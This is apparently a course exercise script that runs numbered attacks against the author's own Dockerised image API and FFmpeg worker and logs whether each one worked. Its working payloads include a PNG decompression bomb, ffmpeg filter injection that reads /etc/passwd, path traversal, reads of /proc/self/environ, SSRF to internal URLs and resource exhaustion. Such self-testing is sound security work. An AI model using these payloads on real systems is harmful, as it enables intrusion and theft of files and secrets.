#!/usr/bin/env python3
"""Exercise 10: "AI as attacker". Runs the 32 attacks from the attack table.

The script is meant to run INSIDE a throwaway container attached to the compose
network, because the FFmpeg worker port is not published to the host and the
host has no Python. From the repository root in PowerShell:

    docker run --rm --user root `
      --network videcodinglabs_2_practice1-network `
      -v ${PWD}:/repo -w /repo `
      -v videcodinglabs_2_shared_data:/data `
      -v /var/run/docker.sock:/var/run/docker.sock `
      videcodinglabs_2-api python attacks/run_attacks.py --out docs/attacks_before.txt

Why each mount / flag:
  * --network ...practice1-network  reach http://api:8000 and http://ffmpeg:8080
                                    like any other container on that network.
  * -v videcodinglabs_2_shared_data:/data
                                    OBSERVER access to the shared volume: used
                                    only to measure files that attacks create,
                                    to place one harmless input image, and to
                                    clean up. Attacks themselves go over HTTP.
  * -v /var/run/docker.sock ...     OBSERVER access to Docker: health status,
    --user root                     OOMKilled, restart count, memory usage and,
                                    for safety, restarting a stuck container.
                                    The socket is root-owned, hence --user root.
                                    Without the socket the heavy attacks are
                                    skipped (they cannot be supervised safely).

Safety (Docker Desktop on a laptop): destructive attacks are scaled down to the
minimum that shows the effect, run one request at a time with client timeouts,
and the script waits until both containers are healthy after each heavy one.

All attack files are generated at runtime in a temporary directory inside the
container, never in the repository.

Sources: the PNG writer follows the PNG specification (W3C, "Portable Network
Graphics (PNG) Specification", chunk layout and CRC-32 over type+data,
https://www.w3.org/TR/png/). The Docker calls use the Docker Engine HTTP API
over the Unix socket (https://docs.docker.com/reference/api/engine/).
Everything else was written for this project.
"""
import argparse
import concurrent.futures as cf
import http.client
import io
import json
import math
import os
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import zlib
from dataclasses import dataclass, field

import numpy as np
import requests
from PIL import Image

API = os.environ.get("ATTACK_API_URL", "http://api:8000")
WORKER = os.environ.get("ATTACK_WORKER_URL", "http://ffmpeg:8080")
DOCKER_SOCK = "/var/run/docker.sock"
DATA_DIR = "/data"                     # shared volume, mounted read-write
API_CONTAINER = "practice1-api"
WORKER_CONTAINER = "practice1-ffmpeg"
PREFIX = "ex10_"                       # every file we create in /data or /tmp

# Bytes of RAM the API allocates per pixel on the /jpeg/encode path
# (measured: 3000x3000 grayscale PNG -> ~1106 MB extra peak RSS).
BYTES_PER_PIXEL_JPEG_PATH = 129
PILLOW_BOMB_ERROR_PIXELS = 178_956_970  # 2 * Image.MAX_IMAGE_PIXELS
API_MAX_IMAGE_PIXELS = 25_000_000       # app/limits.py after the Ex 10 fixes (group E)
MEMORY_ABORT_FRACTION = 0.70            # restart API if it uses > 70% of the VM
BOMB_TARGET_FRACTION = 0.35             # size bomb to peak at ~35% of the VM


# ============================================================
# Output helpers
# ============================================================

class Tee:
    """Write everything to stdout and, optionally, to a UTF-8 file."""

    def __init__(self, path=None):
        self.file = open(path, "w", encoding="utf-8") if path else None

    def __call__(self, text=""):
        print(text, flush=True)
        if self.file:
            self.file.write(text + "\n")
            self.file.flush()


out = Tee()


def snip(text, n=200):
    """First n characters, newlines made visible, for evidence lines."""
    if text is None:
        return ""
    if isinstance(text, bytes):
        text = text.decode("utf-8", "replace")
    return text.replace("\r", "\\r").replace("\n", "\\n")[:n]


@dataclass
class Result:
    """One attack's outcome, as required by the exercise."""
    id: int
    name: str
    target: str
    status: str = "-"
    seconds: float = 0.0
    verdict: str = "-"
    evidence: list = field(default_factory=list)

    def add(self, line):
        self.evidence.append(line)


RESULTS = []
RECORDED_BODIES = {}   # bodies reused by attack 28 (information disclosure)


def report(res):
    """Print one attack block and keep it for the summary."""
    RESULTS.append(res)
    out(f"\n[{res.id:>2}] {res.name}")
    out(f"     target : {res.target}")
    out(f"     status : {res.status}   time: {res.seconds:.2f}s")
    for line in res.evidence:
        out(f"     - {line}")
    out(f"     VERDICT: {res.verdict}")


# ============================================================
# Docker Engine API over the Unix socket (observer only)
# ============================================================

class _UnixHTTPConnection(http.client.HTTPConnection):
    """http.client connection that talks to the Docker Unix socket."""

    def __init__(self, timeout=30):
        super().__init__("localhost", timeout=timeout)

    def connect(self):
        sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        sock.settimeout(self.timeout)
        sock.connect(DOCKER_SOCK)
        self.sock = sock


def docker_available():
    return os.path.exists(DOCKER_SOCK) and os.access(DOCKER_SOCK, os.W_OK)


def docker(method, path, body=None, timeout=30):
    """Call the Docker Engine API; returns parsed JSON (or {}), None on error."""
    if not docker_available():
        return None
    try:
        conn = _UnixHTTPConnection(timeout=timeout)
        payload = json.dumps(body).encode() if body is not None else None
        headers = {"Content-Type": "application/json"} if payload else {}
        conn.request(method, path, body=payload, headers=headers)
        resp = conn.getresponse()
        raw = resp.read()
        conn.close()
        if resp.status >= 400:
            return None
        return json.loads(raw) if raw.strip() else {}
    except (OSError, ValueError, http.client.HTTPException):
        return None


def container_state(name):
    """Health, restart count and OOMKilled flag of a container."""
    info = docker("GET", f"/containers/{name}/json")
    if not info:
        return {"health": "n/a", "restarts": "n/a", "oom": "n/a"}
    state = info.get("State", {})
    return {
        "health": state.get("Health", {}).get("Status", "none"),
        "restarts": info.get("RestartCount"),
        "oom": state.get("OOMKilled"),
        "running": state.get("Running"),
    }


def states_text():
    a, w = container_state(API_CONTAINER), container_state(WORKER_CONTAINER)
    return (f"docker: api={a['health']} (restarts={a['restarts']}, oom={a['oom']}), "
            f"ffmpeg={w['health']} (restarts={w['restarts']}, oom={w['oom']})")


def container_memory(name):
    """Current memory use in bytes (cgroup usage minus inactive file cache)."""
    stats = docker("GET", f"/containers/{name}/stats?stream=false&one-shot=true",
                   timeout=15)
    if not stats:
        return None
    mem = stats.get("memory_stats", {})
    usage = mem.get("usage")
    if usage is None:
        return None
    return usage - mem.get("stats", {}).get("inactive_file", 0)


def restart_container(name):
    docker("POST", f"/containers/{name}/restart?t=5", timeout=60)


def docker_exec(name, cmd):
    """Run a command in a container (used only for cleanup of /tmp files)."""
    created = docker("POST", f"/containers/{name}/exec",
                     {"Cmd": cmd, "User": "1000", "AttachStdout": False,
                      "AttachStderr": False})
    if not created:
        return None
    exec_id = created["Id"]
    docker("POST", f"/exec/{exec_id}/start", {"Detach": True})
    for _ in range(50):
        info = docker("GET", f"/exec/{exec_id}/json")
        if info and not info.get("Running"):
            return info.get("ExitCode")
        time.sleep(0.2)
    return None


# ============================================================
# Monitors: /health latency and container memory during an attack
# ============================================================

def http_health(url, timeout=5):
    """Return latency in seconds, or None if /health failed or timed out."""
    start = time.monotonic()
    try:
        r = requests.get(f"{url}/health", timeout=timeout)
        return time.monotonic() - start if r.status_code == 200 else None
    except requests.RequestException:
        return None


class HealthMonitor(threading.Thread):
    """Poll api and worker /health about once a second during an attack."""

    def __init__(self):
        super().__init__(daemon=True)
        self.stop_event = threading.Event()
        self.samples = {"api": [], "worker": []}

    def run(self):
        while not self.stop_event.is_set():
            for key, url in (("api", API), ("worker", WORKER)):
                self.samples[key].append(http_health(url))
            self.stop_event.wait(1)

    def stop(self):
        self.stop_event.set()
        self.join(timeout=15)

    def summary(self):
        parts = []
        for key, values in self.samples.items():
            ok = [v for v in values if v is not None]
            fails = len(values) - len(ok)
            worst = f"{max(ok):.2f}s" if ok else "-"
            parts.append(f"{key} /health: {len(values)} probes, max latency "
                         f"{worst}, {fails} failed/timed out (5s)")
        return "; ".join(parts)

    def worst(self, key):
        values = self.samples[key]
        if any(v is None for v in values):
            return float("inf")
        return max(values) if values else 0.0


# Runs INSIDE the target container (via docker exec) and prints the cgroup's
# anonymous memory (process heap, not file cache) every 20 ms. Docker's own
# stats endpoint is far too slow for requests that finish in under a second.
_SAMPLER = (
    "import time\n"
    "end = time.time() + {secs}\n"
    "while time.time() < end:\n"
    "    with open('/sys/fs/cgroup/memory.stat') as f:\n"
    "        for line in f:\n"
    "            if line.startswith('anon '):\n"
    "                print(line.split()[1], flush=True)\n"
    "                break\n"
    "    time.sleep(0.02)\n"
)


class MemoryMonitor(threading.Thread):
    """Track peak anonymous memory of a container at 20 ms resolution;
    optionally restart the container when it crosses a safety limit."""

    def __init__(self, name, abort_bytes=None, max_seconds=200):
        super().__init__(daemon=True)
        self.name = name
        self.abort_bytes = abort_bytes
        self.max_seconds = max_seconds
        self.baseline = None
        self.peak = 0
        self.aborted = False
        self.conn = None
        self.ready = threading.Event()

    def run(self):
        created = docker("POST", f"/containers/{self.name}/exec", {
            "Cmd": ["python3", "-c", _SAMPLER.format(secs=self.max_seconds)],
            "User": "1000", "AttachStdout": True, "AttachStderr": False,
            "Tty": True})
        if not created:
            self.ready.set()
            return
        try:
            self.conn = _UnixHTTPConnection(timeout=self.max_seconds + 30)
            self.conn.request("POST", f"/exec/{created['Id']}/start",
                              body=json.dumps({"Detach": False, "Tty": True}),
                              headers={"Content-Type": "application/json"})
            resp = self.conn.getresponse()
            while True:
                line = resp.readline()
                if not line:
                    break                      # sampler ended / container restarted
                try:
                    value = int(line.strip())
                except ValueError:
                    continue
                if self.baseline is None:
                    self.baseline = value
                    self.ready.set()
                self.peak = max(self.peak, value)
                if self.abort_bytes and value > self.abort_bytes and not self.aborted:
                    self.aborted = True
                    restart_container(self.name)   # safety guard
        except (OSError, http.client.HTTPException):
            pass
        finally:
            self.ready.set()

    def start(self):
        super().start()
        self.ready.wait(timeout=10)            # have a baseline before attacking

    def stop(self):
        time.sleep(0.2)                        # catch the tail of the spike
        if self.conn is not None:
            try:
                self.conn.sock.shutdown(socket.SHUT_RDWR)
            except (OSError, AttributeError):
                pass
        self.join(timeout=10)

    def text(self):
        if self.baseline is None:
            return f"{self.name} memory: n/a (no docker socket)"
        extra = " -> SAFETY GUARD restarted the container" if self.aborted else ""
        return (f"{self.name} process memory (cgroup anon, 20 ms sampling): "
                f"baseline {self.baseline / 2**20:.0f} MB, peak "
                f"{self.peak / 2**20:.0f} MB "
                f"(+{(self.peak - self.baseline) / 2**20:.0f} MB){extra}")

    def delta_mb(self):
        return 0 if self.baseline is None else (self.peak - self.baseline) / 2**20


def wait_healthy(label, max_wait=240, restart_after=120):
    """Wait until both services answer /health and docker says healthy.

    If the API (or worker) is still stuck after `restart_after` seconds it is
    restarted, because some attacks keep it busy for many minutes.
    """
    start = time.monotonic()
    restarted = []
    while time.monotonic() - start < max_wait:
        api_ok = http_health(API, timeout=3) is not None
        worker_ok = http_health(WORKER, timeout=3) is not None
        a, w = container_state(API_CONTAINER), container_state(WORKER_CONTAINER)
        docker_ok = (not docker_available()
                     or (a["health"] == "healthy" and w["health"] == "healthy"))
        if api_ok and worker_ok and docker_ok:
            how = f" after restarting {', '.join(restarted)}" if restarted else ""
            return (f"recovered (both healthy) {time.monotonic() - start:.0f}s "
                    f"after {label}{how}")
        if time.monotonic() - start > restart_after and docker_available():
            if not api_ok and API_CONTAINER not in restarted:
                restart_container(API_CONTAINER)
                restarted.append(API_CONTAINER)
            if not worker_ok and WORKER_CONTAINER not in restarted:
                restart_container(WORKER_CONTAINER)
                restarted.append(WORKER_CONTAINER)
        time.sleep(3)
    return f"NOT healthy {max_wait}s after {label}: {states_text()}"


# ============================================================
# Attack payload generators (all in memory or in a temp dir)
# ============================================================

def png_bytes(arr):
    buf = io.BytesIO()
    Image.fromarray(arr).save(buf, format="PNG")
    return buf.getvalue()


def jpeg_bytes(arr, quality=90):
    buf = io.BytesIO()
    Image.fromarray(arr).save(buf, format="JPEG", quality=quality)
    return buf.getvalue()


def small_image(seed=0, h=120, w=180):
    return np.random.default_rng(seed).integers(0, 256, (h, w, 3), dtype=np.uint8)


def _png_chunk(kind, data):
    """PNG chunk: length, type, data, CRC-32 over type+data (W3C PNG spec)."""
    return (struct.pack(">I", len(data)) + kind + data
            + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF))


def png_header_only(width, height):
    """A tiny PNG that only DECLARES huge dimensions (8-bit grayscale).

    Pillow checks the declared size when opening, so the pixel data can be
    a single compressed row: the file stays a few hundred bytes.
    """
    ihdr = struct.pack(">IIBBBBB", width, height, 8, 0, 0, 0, 0)
    idat = zlib.compress(b"\x00" * (width + 1))
    return (b"\x89PNG\r\n\x1a\n" + _png_chunk(b"IHDR", ihdr)
            + _png_chunk(b"IDAT", idat) + _png_chunk(b"IEND", b""))


def png_solid_streamed(path, size):
    """A complete, valid size x size black grayscale PNG, compressed row by
    row so the generator never holds the raw image in memory."""
    comp = zlib.compressobj(9)
    row = b"\x00" * (size + 1)               # filter byte 0 + zero pixels
    with open(path, "wb") as fh:
        fh.write(b"\x89PNG\r\n\x1a\n")
        fh.write(_png_chunk(b"IHDR", struct.pack(">IIBBBBB", size, size,
                                                 8, 0, 0, 0, 0)))
        chunks = [comp.compress(row) for _ in range(size)]
        chunks.append(comp.flush())
        fh.write(_png_chunk(b"IDAT", b"".join(chunks)))
        fh.write(_png_chunk(b"IEND", b""))
    return os.path.getsize(path)


# ============================================================
# Thin HTTP helpers
# ============================================================

def api_upload(path, data, filename="img.png", params=None, timeout=60):
    """POST a file to the API; returns (status_or_error, seconds, body)."""
    start = time.monotonic()
    try:
        r = requests.post(f"{API}{path}", params=params, timeout=timeout,
                          files={"file": (filename, data, "application/octet-stream")})
        return r.status_code, time.monotonic() - start, r
    except requests.RequestException as exc:
        return type(exc).__name__, time.monotonic() - start, None


def worker_post(path, payload=None, raw=None, timeout=90):
    """POST JSON (or raw bytes) to the worker; returns (status, seconds, response)."""
    data = raw if raw is not None else json.dumps(payload).encode()
    start = time.monotonic()
    try:
        r = requests.post(f"{WORKER}{path}", data=data, timeout=timeout,
                          headers={"Content-Type": "application/json"})
        return r.status_code, time.monotonic() - start, r
    except requests.RequestException as exc:
        return f"{type(exc).__name__}", time.monotonic() - start, None


def run_args(args, timeout=90):
    """Abuse /run with arbitrary ffmpeg args; returns (status, seconds, json)."""
    status, secs, r = worker_post("/run", {"args": args}, timeout=timeout)
    body = {}
    if r is not None:
        try:
            body = r.json()
        except ValueError:
            body = {"raw": r.text}
    return status, secs, body


def worker_file_exists(path):
    """Does `path` exist inside the worker container? (observer check)

    Uses `docker exec test -f` when the socket is available, because /run
    (the attack vector used before) no longer exists after the fixes.
    """
    rc = docker_exec(WORKER_CONTAINER, ["test", "-f", path])
    if rc is not None:
        return rc == 0
    _, _, body = run_args(["-v", "error", "-i", path, "-f", "null", "-"])
    return body.get("returncode") == 0


def data_put(name, data):
    """Place an input file in the shared volume (observer helper)."""
    with open(os.path.join(DATA_DIR, name), "wb") as fh:
        fh.write(data)


def data_files():
    try:
        return sorted(os.listdir(DATA_DIR))
    except OSError:
        return []


def data_cleanup(only_ours=False):
    removed = 0
    for name in data_files():
        if only_ours and not name.startswith(PREFIX):
            continue
        try:
            os.remove(os.path.join(DATA_DIR, name))
            removed += 1
        except OSError:
            pass
    return removed


# ============================================================
# Phase 1: controls and configuration findings
# ============================================================

def attack_30():
    res = Result(30, "Worker reachable without authentication",
                 f"{WORKER}/health from an arbitrary container")
    start = time.monotonic()
    try:
        r = requests.get(f"{WORKER}/health", timeout=5)
        res.status, res.seconds = r.status_code, time.monotonic() - start
        res.add(f"body: {snip(r.text)}")
        res.add("no token / no allow-list: any container on practice1-network "
                "(including `docker compose run` one-offs) can call /run")
        res.verdict = "WORKED" if r.status_code == 200 else "BLOCKED"
    except requests.RequestException as exc:
        res.status, res.verdict = type(exc).__name__, "BLOCKED"
    report(res)


def attack_29():
    res = Result(29, "No resource limits in compose (amplifier)",
                 "docker-compose.yml: mem_limit / cpus / pids_limit / read_only")
    findings, unlimited = [], True
    for name in (API_CONTAINER, WORKER_CONTAINER):
        info = docker("GET", f"/containers/{name}/json")
        if not info:
            res.add("n/a: no docker socket")
            res.verdict = "PARTIAL"
            report(res)
            return
        hc = info["HostConfig"]
        line = (f"{name}: Memory={hc.get('Memory')} NanoCpus={hc.get('NanoCpus')} "
                f"PidsLimit={hc.get('PidsLimit')} ReadonlyRootfs={hc.get('ReadonlyRootfs')}")
        findings.append(line)
        unlimited &= not hc.get("Memory") and not hc.get("NanoCpus")
    for line in findings:
        res.add(line)
    res.add("0 / None = unlimited: one container can use the whole Docker VM")
    res.status, res.verdict = "config", "WORKED" if unlimited else "BLOCKED"
    report(res)


def attack_2():
    res = Result(2, "Decompression bomb 50000x50000 PNG", "POST /jpeg/encode")
    bomb = png_header_only(50000, 50000)
    status, secs, r = api_upload("/jpeg/encode", bomb, "bomb.png")
    res.status, res.seconds = status, secs
    res.add(f"upload size: {len(bomb)} bytes, declares 2,500,000,000 pixels")
    res.add(f"body: {snip(r.text if r is not None else '')}")
    res.verdict = "BLOCKED" if status == 400 else "WORKED"
    report(res)


def attack_5():
    res = Result(5, "Truncated JPEG", "POST /image/resize")
    data = jpeg_bytes(small_image(5, 200, 300))
    data = data[: len(data) // 2]
    status, secs, r = api_upload("/image/resize", data, "trunc.jpg")
    res.status, res.seconds = status, secs
    body = r.text if r is not None else ""
    RECORDED_BODIES[5] = body
    res.add(f"upload: first half of a 300x200 JPEG ({len(data)} bytes)")
    res.add(f"body: {snip(body)}")
    res.verdict = "BLOCKED" if status == 400 else "WORKED"
    report(res)


def attack_6():
    res = Result(6, "Non-image file renamed .png", "POST /image/chroma")
    data = b"This is not an image, it is plain text.\n" * 50
    status, secs, r = api_upload("/image/chroma", data, "fake.png")
    res.status, res.seconds = status, secs
    res.add(f"body: {snip(r.text if r is not None else '')}")
    res.verdict = "BLOCKED" if status == 400 else "WORKED"
    report(res)


def attack_7():
    res = Result(7, "Empty file", "POST /jpeg/encode")
    status, secs, r = api_upload("/jpeg/encode", b"", "empty.png")
    res.status, res.seconds = status, secs
    res.add(f"body: {snip(r.text if r is not None else '')}")
    res.verdict = "BLOCKED" if status == 400 else "WORKED"
    report(res)


def attack_9():
    res = Result(9, "Client filename ../../etc/passwd and /etc/passwd",
                 "POST /image/resize")
    data = png_bytes(small_image(9, 64, 64))
    statuses, total = [], 0.0
    for fname in ("../../etc/passwd", "/etc/passwd"):
        status, secs, _ = api_upload("/image/resize", data, fname)
        statuses.append(status)
        total += secs
        res.add(f"filename {fname!r}: HTTP {status}")
    leftovers = [f for f in data_files() if "passwd" in f]
    res.add(f"files named *passwd* in /data afterwards: {leftovers or 'none'}")
    res.add("API stores uploads under uuid names; the client filename is never used")
    res.status, res.seconds = "/".join(map(str, statuses)), total
    res.verdict = "BLOCKED" if not leftovers else "WORKED"
    report(res)


def attack_26():
    res = Result(26, "100 concurrent resizes: temp-file collisions in /data",
                 "POST /image/resize x100 (different solid colours)")
    colours = [((i * 37) % 256, (i * 91) % 256, (i * 151) % 256) for i in range(100)]

    def one(i):
        arr = np.zeros((64, 64, 3), dtype=np.uint8)
        arr[:] = colours[i]
        status, _, r = api_upload("/image/resize", png_bytes(arr), f"c{i}.png",
                                  params={"scale": 2}, timeout=120)
        if status != 200:
            return i, status, False
        got = np.array(Image.open(io.BytesIO(r.content)).convert("RGB"))
        ok = np.abs(got.astype(int) - np.array(colours[i])).max() <= 3
        return i, status, ok

    start = time.monotonic()
    with cf.ThreadPoolExecutor(max_workers=100) as pool:
        results = list(pool.map(one, range(100)))
    res.seconds = time.monotonic() - start
    ok = sum(1 for _, s, good in results if s == 200 and good)
    wrong = [i for i, s, good in results if s == 200 and not good]
    errors = [s for _, s, _ in results if s != 200]
    res.status = f"{ok}/100 correct"
    res.add(f"wrong image returned: {wrong or 'none'}; non-200: {errors or 'none'}")
    res.add(f"/data files left: {len(data_files())}")
    res.add("names use uuid4().hex, and the single event loop serialises requests")
    res.verdict = "BLOCKED" if ok == 100 else "WORKED"
    report(res)


# ============================================================
# Phase 2: worker attacks (10-20)
# ============================================================

def attack_10():
    res = Result(10, "Worker path escape: absolute / ../ input paths",
                 f"{WORKER}/resize and /chroma")
    s1, t1, r1 = worker_post("/resize", {"input_file": "/etc/passwd",
                                         "output_file": PREFIX + "o.png"})
    s2, t2, r2 = worker_post("/resize", {"input_file": "/etc/does-not-exist",
                                         "output_file": PREFIX + "o.png"})
    s3, t3, r3 = worker_post("/chroma", {"input_file": "../etc/hostname",
                                         "output_file": PREFIX + "o.png"})
    b1 = r1.text if r1 is not None else ""
    RECORDED_BODIES[10] = b1
    res.status, res.seconds = f"{s1}/{s2}/{s3}", t1 + t2 + t3
    res.add(f"/etc/passwd (exists): HTTP {s1}, stderr shows ffmpeg opened it: "
            f"{'/etc/passwd' in b1 and 'Invalid data' in b1}")
    res.add(f"  body: {snip(b1)}")
    res.add(f"/etc/does-not-exist: HTTP {s2}, body: "
            f"{snip(r2.text if r2 is not None else '', 120)}")
    res.add(f"../etc/hostname via /chroma: HTTP {s3}, body: "
            f"{snip(r3.text if r3 is not None else '', 120)}")
    oracle = s1 != s2
    res.add(f"file-existence oracle (different answers for existing vs missing): {oracle}")
    res.verdict = "WORKED" if oracle and "/etc/passwd" in b1 else "BLOCKED"
    report(res)


def attack_11():
    res = Result(11, "Worker writes outside /data via output_file",
                 f"{WORKER}/chroma and /resize")
    data_put(PREFIX + "in.png", png_bytes(np.zeros((240, 320, 3), np.uint8)))
    total = 0.0
    s1, t, r1 = worker_post("/chroma", {"input_file": PREFIX + "in.png",
                                        "output_file": "/tmp/ex10_pwn_chroma.png"})
    total += t
    s2, t, r2 = worker_post("/resize", {"input_file": PREFIX + "in.png",
                                        "output_file": "../tmp/ex10_pwn_resize.png",
                                        "scale": 2})
    total += t
    s3, t, r3 = worker_post("/chroma", {"input_file": PREFIX + "in.png",
                                        "output_file": "/usr/local/bin/ex10_pwn.png"})
    total += t
    e1 = worker_file_exists("/tmp/ex10_pwn_chroma.png")
    e2 = worker_file_exists("/tmp/ex10_pwn_resize.png")
    # Judge the system-dir write by whether the file exists, not by the text
    # of ffmpeg's error message.
    sys_denied = not worker_file_exists("/usr/local/bin/ex10_pwn.png")
    res.status, res.seconds = f"{s1}/{s2}/{s3}", total
    res.add(f"/tmp/ex10_pwn_chroma.png created in the worker: {e1}")
    res.add(f"../tmp/ex10_pwn_resize.png created in the worker: {e2}")
    res.add(f"/usr/local/bin/ex10_pwn.png NOT created (write refused) = {sys_denied} "
            "(non-root user from Ex 9 limits the damage)")
    res.verdict = ("WORKED" if (e1 or e2) and not sys_denied
                   else "PARTIAL" if (e1 or e2) else "BLOCKED")
    if res.verdict == "PARTIAL":
        res.add("PARTIAL = writes anywhere UID 1000 can write, but not system dirs")
    report(res)


def attack_12():
    res = Result(12, "Filter injection through the `scale` value",
                 f"{WORKER}/resize  -vf scale=iw/{{scale}}:ih/{{scale}}")
    data_put(PREFIX + "in.png", png_bytes(np.zeros((240, 320, 3), np.uint8)))
    # The worker builds `scale=iw/{scale}:ih/{scale}`, so the value appears
    # TWICE. "1:ih/1," closes a valid scale filter, then sendcmd reads a file
    # and quotes its lines in the error. The trailing metadata ... value='
    # opens a quote that swallows the second copy of the value.
    # (A drawtext variant was tried by hand: it cannot be made to parse here,
    # because the swallowed text would need two levels of escaping.)
    swallow = ",metadata=mode=add:key=k:value='"
    s, t, r = worker_post("/resize", {
        "input_file": PREFIX + "in.png", "output_file": PREFIX + "leak.png",
        "scale": "1:ih/1,sendcmd=f=/etc/passwd" + swallow})
    body = r.json() if r is not None and r.ok else {}
    stderr = body.get("stderr", "") or ""
    leaked = "root:" in stderr
    res.add(f"command run by the worker: {snip(body.get('command'), 200)}")
    res.add(f"sendcmd=f=/etc/passwd: HTTP {s}, file content quoted in stderr: {leaked}")
    if leaked:
        line = next(ln for ln in stderr.splitlines() if "root:" in ln)
        res.add(f"    stderr line: {snip(line, 160)}")
    res.status, res.seconds = s, t
    res.verdict = "WORKED" if leaked else "BLOCKED"
    report(res)


def attack_13():
    res = Result(13, "/run reads arbitrary files (bytes returned in stdout)",
                 f"{WORKER}/run  -f rawvideo -s 1x1 -i <file> -f rawvideo -")
    total, hits, codes = 0.0, 0, []
    for path, marker in (("/etc/passwd", "root:x:0:0"),
                         ("/proc/self/environ", "SHARED_DATA_DIR"),
                         ("/usr/local/bin/ffmpeg_worker.py", "class FFmpegHandler")):
        s, t, body = run_args(["-v", "error", "-f", "rawvideo", "-pix_fmt", "gray",
                               "-s", "1x1", "-i", path, "-f", "rawvideo", "-"])
        total += t
        codes.append(s)
        stdout = body.get("stdout", "") or ""
        found = marker in stdout
        hits += found
        res.add(f"{path}: HTTP {s}, {len(stdout)} bytes leaked, contains "
                f"{marker!r}: {found}; first bytes: {snip(stdout.replace(chr(0), ' '), 80)}")
    res.status, res.seconds = "/".join(map(str, codes)), total
    res.verdict = "WORKED" if hits else "BLOCKED"
    report(res)


def attack_14():
    res = Result(14, "/run writes files outside /data",
                 f"{WORKER}/run  ... -y /tmp/ex10_pwned.png")
    s, t, body = run_args(["-v", "error", "-f", "lavfi", "-i", "color=s=16x16",
                           "-frames:v", "1", "-y", "/tmp/ex10_pwned.png"])
    s2, t2, body2 = run_args(["-v", "error", "-f", "lavfi", "-i", "color=s=16x16",
                              "-frames:v", "1", "-y", "/usr/local/bin/ex10_pwned.png"])
    created = worker_file_exists("/tmp/ex10_pwned.png")
    denied = not worker_file_exists("/usr/local/bin/ex10_pwned.png")
    res.status, res.seconds = f"{s}/{s2}", t + t2
    res.add(f"/tmp/ex10_pwned.png: returncode {body.get('returncode')}, exists: {created}")
    res.add(f"/usr/local/bin/ex10_pwned.png: returncode {body2.get('returncode')}, "
            f"NOT created (write refused) = {denied} (Ex 9 non-root)")
    res.verdict = ("WORKED" if created and not denied
                   else "PARTIAL" if created else "BLOCKED")
    if res.verdict == "PARTIAL":
        res.add("PARTIAL = writes anywhere UID 1000 can write, but not system dirs")
    report(res)


def attack_15():
    res = Result(15, "SSRF: ffmpeg fetches internal URLs",
                 f"{WORKER}/run  -i http://api:8000/openapi.json")
    s, t, body = run_args(["-v", "error", "-f", "rawvideo", "-pix_fmt", "gray",
                           "-s", "1x1", "-i", f"{API}/openapi.json",
                           "-f", "rawvideo", "-"])
    stdout = body.get("stdout", "") or ""
    found = '"openapi"' in stdout
    res.status, res.seconds = s, t
    res.add(f"{len(stdout)} bytes of the API's OpenAPI document returned through "
            f"the worker: {found}")
    res.add(f"first bytes: {snip(stdout, 120)}")
    res.add("external URLs were not tried on purpose (no traffic leaves the laptop)")
    res.verdict = "WORKED" if found else "BLOCKED"
    report(res)


def _fallback_check(res, label):
    """While the worker is busy: does the API silently fall back / 503?"""
    from services.ffmpeg_client import FFmpegClient
    arr = small_image(16)
    status, secs, r = api_upload("/image/resize", png_bytes(arr), "f.png",
                                 params={"scale": 2}, timeout=30)
    fallback = False
    if status == 200:
        got = np.array(Image.open(io.BytesIO(r.content)).convert("RGB"))
        local = FFmpegClient(base_url="http://unused", shared_data_dir="/tmp")
        fallback = np.array_equal(got, local._resize_local(arr, 2))
    res.add(f"{label}: /image/resize HTTP {status} in {secs:.1f}s, output "
            f"identical to the Pillow fallback: {fallback}")
    status_b, secs_b, rb = api_upload("/battle", png_bytes(arr), "b.png",
                                      params={"target_size_bytes": 5000}, timeout=60)
    res.add(f"{label}: /battle HTTP {status_b} in {secs_b:.1f}s: "
            f"{snip(rb.text if rb is not None else '', 120)}")
    return fallback, status_b


def attack_16():
    res = Result(16, "/run 8192x8192 for 20 s: single-threaded worker blocked",
                 f"{WORKER}/run  -re -f lavfi -i color=s=8192x8192:r=1 -t 20")
    mem = MemoryMonitor(WORKER_CONTAINER)
    mem.start()
    box = {}

    def heavy():
        box["r"] = run_args(["-v", "error", "-re", "-f", "lavfi", "-i",
                             "color=s=8192x8192:r=1", "-t", "20",
                             "-f", "null", "-"], timeout=90)

    th = threading.Thread(target=heavy)
    start = time.monotonic()
    th.start()
    time.sleep(3)
    direct = http_health(WORKER, timeout=3)
    res.add(f"worker /health while busy: "
            f"{'timed out (3s)' if direct is None else f'{direct:.2f}s'}")
    fallback, battle_status = _fallback_check(res, "during attack")
    th.join(timeout=120)
    res.seconds = time.monotonic() - start
    mem.stop()
    status, _, body = box.get("r", ("-", 0, {}))
    res.status = status
    res.add(f"ffmpeg returncode {body.get('returncode')}; {mem.text()}")
    res.add(states_text())
    res.add(wait_healthy("attack 16"))
    res.verdict = "WORKED" if fallback or battle_status == 503 else "BLOCKED"
    report(res)


def attack_17():
    res = Result(17, "/run fills the shared volume, -t 5",
                 f"{WORKER}/run  -f lavfi -i color=s=1920x1080 -t 5 -c:v rawvideo /data/...")
    target = os.path.join(DATA_DIR, PREFIX + "fill.avi")
    s, t, body = run_args(["-v", "error", "-f", "lavfi", "-i", "color=s=1920x1080",
                           "-t", "5", "-c:v", "rawvideo", "-y", target], timeout=90)
    size = os.path.getsize(target) if os.path.exists(target) else 0
    res.status, res.seconds = s, t
    res.add(f"file written: {size / 2**20:.0f} MB in {t:.1f}s "
            f"({size / 2**20 / max(t, 0.01):.0f} MB/s), returncode {body.get('returncode')}")
    res.add("nothing cleans it up; repeating it fills the Docker VM disk")
    if os.path.exists(target):
        os.remove(target)
        res.add("file deleted by the script; /data files now: "
                f"{len(data_files())}")
    res.add(wait_healthy("attack 17"))
    res.verdict = "WORKED" if size > 100 * 2**20 else "BLOCKED"
    report(res)


def attack_18():
    res = Result(18, "/run huge stdout buffered in worker RAM, -t 5",
                 f"{WORKER}/run  -f lavfi -i color=s=1280x720 -t 5 -f rawvideo -")
    mem = MemoryMonitor(WORKER_CONTAINER)
    mem.start()
    s, t, body = run_args(["-v", "error", "-f", "lavfi", "-i", "color=s=1280x720",
                           "-t", "5", "-f", "rawvideo", "-"], timeout=90)
    time.sleep(1)
    mem.stop()
    res.status, res.seconds = s, t
    res.add("expected raw output: 125 frames x 1.38 MB = ~173 MB")
    res.add(f"response: success={body.get('success')}, error="
            f"{snip(body.get('error'), 120)}")
    res.add(mem.text())
    res.add(wait_healthy("attack 18"))
    res.verdict = ("WORKED" if mem.delta_mb() > 100
                   else "PARTIAL" if mem.baseline is None else "BLOCKED")
    report(res)


